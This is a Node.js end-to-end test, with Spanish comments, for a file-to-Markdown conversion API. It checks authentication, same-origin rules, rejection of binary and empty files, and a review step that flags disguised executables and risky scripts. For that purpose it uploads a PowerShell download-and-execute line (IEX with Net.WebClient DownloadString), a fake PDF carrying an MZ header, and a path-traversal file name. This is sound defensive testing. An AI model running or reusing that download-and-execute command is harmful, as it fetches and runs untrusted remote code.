'use strict';
// «hashcod ver» (Hashcod Command): /api/hashcod-file-text por HTTPS real (router.php + php-cgi) con el conversor compilado
// (opencriptg-web/cmd/docmd). Sin sesión → 401; sin cabecera de la misma página → 403; un Word y un CSV → Markdown; un binario
// → 422 con el motivo; vacío → 422; nombre con ruta → solo se usa el nombre.
//   node tests/e2e/test_file_text_http.js
const assert = require('node:assert/strict');
const { execFileSync } = require('node:child_process');
const fs = require('node:fs'), os = require('node:os'), path = require('node:path'), crypto = require('node:crypto');
const root = path.resolve(__dirname, '../..');
const { trustedTls, httpsPhp } = require('./lib/https-front');
const tls = trustedTls();

(async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'file-text-'));
  let app;
  try {
    const bin = path.join(tmp, 'hashcod-docmd');
    execFileSync('go', ['build', '-o', bin, './cmd/docmd'], { cwd: path.join(root, 'opencriptg-web'), stdio: 'pipe', env: { ...process.env, GOTOOLCHAIN: process.env.GOTOOLCHAIN || 'go1.26.11' } });
    // Un .docx mínimo (ZIP con word/document.xml), hecho con la biblioteca estándar de Python.
    const docx = path.join(tmp, 'informe.docx');
    execFileSync('python3', ['-I', '-c', `import zipfile,sys
z=zipfile.ZipFile(sys.argv[1],'w')
z.writestr('[Content_Types].xml','<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
z.writestr('word/document.xml','<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Informe trimestral de Hashcod</w:t></w:r></w:p><w:p><w:r><w:t>Ventas en alza: 42 %</w:t></w:r></w:p></w:body></w:document>')
z.close()`, docx]);
    const env = { HASHCOD_SEAL_DB: path.join(tmp, 'db.sqlite'), HASHCOD_SEAL_DATA_DIR: path.join(tmp, 'data'), HASHCOD_SEAL_DOMAIN: 'hashcodcodespace.dev', RENDER: 'true', L8_AUTH_PEPPER: 'p'.repeat(40),
      APP_ENV: 'test', L8_DATA_ENCRYPTION_KEY: crypto.randomBytes(32).toString('hex'), HASHCOD_OTS_CALENDARS: 'off', HASHCOD_STATE_DATABASE_URL: '', HASHCOD_DOCMD_BIN: bin };
    app = await httpsPhp({ script: path.join(root, 'router.php'), cwd: root, env, tls });
    const base = app.url, host = base.replace('https://', '');
    const seal = o => execFileSync('php', ['-r', "require 'mldsa-access.php'; echo mldsaSeal(json_decode($argv[1],true));", JSON.stringify(o)], { cwd: root, encoding: 'utf8', env: { ...process.env, ...env } }).trim();
    const exp = Math.floor(Date.now() / 1000) + 86400;
    const period = 'hashcod_platform_period_v1=' + seal({ kind: 'platform-period-v1', host, state: 'active', subscription: { tier: 'pro', expiresAt: exp + 800000 }, days: 10, expiresAt: exp, proExpiresAt: exp, trialEndsAt: exp, token: 't' });
    const consent = 'hashcod_policy_consent_v1=' + seal({ kind: 'policy-consent-v1', host, version: '2026.09.18-2', receipt: '0b9c1f3e-1a2b-4c3d-8e4f-5a6b7c8d9e0f', acceptedAt: Math.floor(Date.now() / 1000) });
    const auth = 'hashcod_auth_v1=' + seal({ kind: 'auth-v1', host, uid: '33333333-2222-4333-8444-555555555555', email: 'ana@example.com', exp, ca: 0, ep: 0 });
    const send = (name, body, { cookies = [period, consent, auth], xrw = true } = {}) => fetch(base + '/api/hashcod-file-text', { method: 'POST', body,
      headers: { Cookie: cookies.join('; '), Origin: base, 'Content-Type': 'application/octet-stream', 'X-Hashcod-File-Name': encodeURIComponent(name), ...(xrw ? { 'X-Requested-With': 'XMLHttpRequest' } : {}) } });

    let r = await send('datos.csv', 'a,b\n1,2\n', { cookies: [period, consent] });
    assert.ok([401, 403].includes(r.status), 'sin sesión no se convierte nada: ' + r.status + ' ' + await r.text());
    r = await send('datos.csv', 'a,b\n1,2\n', { xrw: false });
    assert.equal(r.status, 403, 'solo desde la misma página');

    r = await send('Informe trimestral.docx', fs.readFileSync(docx));
    let d = await r.json();
    assert.equal(r.status, 200, JSON.stringify(d)); assert.equal(d.ok, true);
    assert.match(d.markdown, /Informe trimestral de Hashcod/); assert.match(d.markdown, /Ventas en alza: 42 %/);
    assert.equal(r.headers.get('cache-control'), 'no-store, private');
    assert.equal(d.review.notable, false); assert.equal(d.review.sha256, crypto.createHash('sha256').update(fs.readFileSync(docx)).digest('hex'));

    r = await send('../../etc/ventas ñ.csv', 'producto,unidades\nCafé,12\n');
    d = await r.json();
    assert.equal(d.ok, true); assert.equal(d.format, 'CSV'); assert.match(d.markdown, /\| Café \| 12 \|/);

    r = await send('foto.bin', Buffer.from([0, 1, 2, 3, 0, 255]));
    d = await r.json();
    assert.equal(r.status, 422); assert.match(d.error, /^Formato no admitido/);
    // Revisión (internal/filereview, derivado de LazaScope): huella, programa disfrazado y señales de un script.
    assert.equal(d.review.notable, false, 'un binario cualquiera: huella, sin nada llamativo');
    r = await send('factura.pdf', Buffer.concat([Buffer.from('MZ\x90\x00'), crypto.randomBytes(64)]));
    d = await r.json();
    assert.equal(r.status, 422); assert.match(d.error, /^Es un programa de Windows: no se muestra como texto\.$/); assert.equal(d.review.kind, 'programa de Windows'); assert.equal(d.review.notable, true);
    assert.match(d.review.notes[0], /«pdf»/); assert.match(d.review.sha256, /^[0-9a-f]{64}$/);
    r = await send('instalar.ps1', "IEX (New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')\n");
    d = await r.json();
    assert.equal(d.ok, true); assert.equal(d.review.script, true); assert.deepEqual(d.review.signs, ['Descarga algo de internet.', 'Ejecuta un texto como órdenes, así que lo que hace puede cambiar sin que cambie el archivo.']);
    assert.equal(d.review.sha256, crypto.createHash('sha256').update("IEX (New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')\n").digest('hex'));
    r = await send('vacio.txt', Buffer.alloc(0));
    assert.equal(r.status, 422);
    assert.equal(fs.readdirSync(tmp).filter(f => !['hashcod-docmd', 'informe.docx', 'data', 'db.sqlite'].includes(f)).length, 0, 'no se guarda nada junto al conversor');
    console.log('hashcod-file-text: sesión y misma página obligatorias; Word y CSV → Markdown; binario y vacío rechazados; revisión con huella, programa disfrazado y señales de script; nada se guarda.');
  } finally { app?.close(); fs.rmSync(tmp, { recursive: true, force: true }); }
})().catch(e => { console.error(e); process.exitCode = 1; });
